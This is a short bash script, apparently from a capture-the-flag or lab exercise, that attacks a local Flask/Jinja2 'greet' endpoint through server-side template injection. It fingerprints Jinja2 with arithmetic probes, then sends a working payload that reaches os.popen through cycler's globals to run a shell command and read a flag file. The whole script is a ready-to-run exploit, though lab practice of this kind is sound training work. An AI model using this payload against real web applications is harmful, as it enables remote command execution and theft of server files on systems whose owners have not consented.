#!/usr/bin/env bash
# 21 SSTI from a Kali terminal: {{7*7}} and {{7*'7'}} fingerprint Jinja2, then reach os.popen via cycler's globals.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/greet
for p in '{{7*7}}' "{{7*'7'}}"; do echo "$p -> $(curl -s -G $U --data-urlencode "name=$p" | grep -o 'Hello[^<]*' | head -1)"; done
curl -s -G $U --data-urlencode "name={{cycler.__init__.__globals__.os.popen('cat secret/ssti_flag.txt').read()}}" | tee /tmp/wk/w21 | grep -o 'FLAG{[^}]*}' | head -1
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w21 | head -1)"
